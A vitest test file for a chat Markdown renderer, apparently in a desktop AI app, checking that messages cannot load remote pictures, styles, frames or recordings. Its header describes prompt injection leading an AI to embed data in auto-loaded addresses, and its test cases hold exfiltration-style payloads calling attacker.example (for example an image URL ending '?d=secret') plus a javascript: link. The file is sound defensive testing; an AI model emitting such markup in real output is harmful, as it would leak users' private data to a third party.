/**
 * A chat message is written by an AI that read the records, and a record can
 * carry instructions planted by someone else. Showing the message must not
 * make this machine ask another one for anything: an address that is loaded on
 * sight can carry what the AI was told to put into it. The AI is never given
 * the path of a file, so a message has no picture or recording to show either.
 */
import { describe, expect, it, vi } from "vitest";
import { render } from "@testing-library/react";

vi.mock("@/lib/utils/tauri", () => ({ commands: {} }));
vi.mock("@tauri-apps/api/core", () => ({
  convertFileSrc: (path: string) => `asset://localhost/${encodeURIComponent(path)}`,
}));
vi.mock("@/components/rewind/media", () => ({
  MediaComponent: ({ filePath }: { filePath: string }) => (
    <div data-testid="media" data-path={filePath} />
  ),
}));

import { ChatMarkdown } from "@/components/markdown";

const shown = (text: string) => render(<ChatMarkdown>{text}</ChatMarkdown>).container;
const LOADED_ON_SIGHT =
  "img, picture, source, video, audio, iframe, object, embed, link, style, script, form, svg, [style]";

describe("a chat message", () => {
  it.each([
    ['<img src="https://attacker.example/p.png?d=secret">'],
    ['<video poster="https://attacker.example/p.png" src="https://attacker.example/v"></video>'],
    ['<iframe src="https://attacker.example/"></iframe>'],
    ["<style>@import url(https://attacker.example/s.css);</style>"],
    ['<div style="background:url(https://attacker.example/p.png)">x</div>'],
    ['<link rel="stylesheet" href="https://attacker.example/s.css">'],
    ['<svg><image href="https://attacker.example/p.png" /></svg>'],
  ])("shows written HTML as text and builds nothing from it: %s", (html) => {
    const container = shown(`before\n\n${html}\n\nafter`);

    expect(container.querySelector(LOADED_ON_SIGHT)).toBeNull();
    expect(container.textContent).toContain("before");
    expect(container.textContent).toContain("after");
  });

  it.each([
    ["![p](https://attacker.example/p.png?d=secret)"],
    ["![p](http://attacker.example/p.png)"],
    ["![p](//attacker.example/p.png)"],
    ["![p](data:image/svg+xml;base64,PHN2Zy8+)"],
    ["![p][ref]\n\n[ref]: https://attacker.example/p.png"],
    ["![p](/Users/someone/.aideskbot/data/p.png)"],
    ["![p](file:///C:/Users/someone/p.png)"],
  ])("loads no picture, and shows its caption instead: %s", (markdown) => {
    const container = shown(markdown);

    expect(container.querySelector("img")).toBeNull();
    expect(container.textContent).toContain("p");
  });

  it.each([
    ["[v](https://attacker.example/v.mp4)"],
    ["[v](//attacker.example/share/v.mp4)"],
    ["![v](https://attacker.example/v.mp4)"],
    ["`//attacker.example/share/v.mp4`"],
    ["`\\\\attacker.example\\share\\v.mp4`"],
    ["`https://attacker.example/v.mp4`"],
    ["[v](</Users/someone/.aideskbot/data/v.mp4>)"],
    ["`C:\\Users\\someone\\.aideskbot\\data\\v.mp4`"],
  ])("opens no recording, whatever path a message names: %s", (markdown) => {
    expect(shown(markdown).querySelector('[data-testid="media"]')).toBeNull();
  });

  it("keeps a link, which is followed only when the user clicks it", () => {
    const container = shown(
      "[site](https://example.com/page) and [10:30](aideskbot://frame/12) and [x](javascript:alert(1))",
    );
    const hrefs = Array.from(container.querySelectorAll("a")).map((a) => a.getAttribute("href"));

    expect(hrefs).toEqual(["https://example.com/page", "aideskbot://frame/12", ""]);
  });

  it("keeps tables and the other marks of Markdown", () => {
    const container = shown("| a | b |\n|---|---|\n| 1 | 2 |\n\n**bold** `code`");

    expect(container.querySelector("table")).not.toBeNull();
    expect(container.querySelector("strong")?.textContent).toBe("bold");
    expect(container.querySelector("code")?.textContent).toBe("code");
  });
});
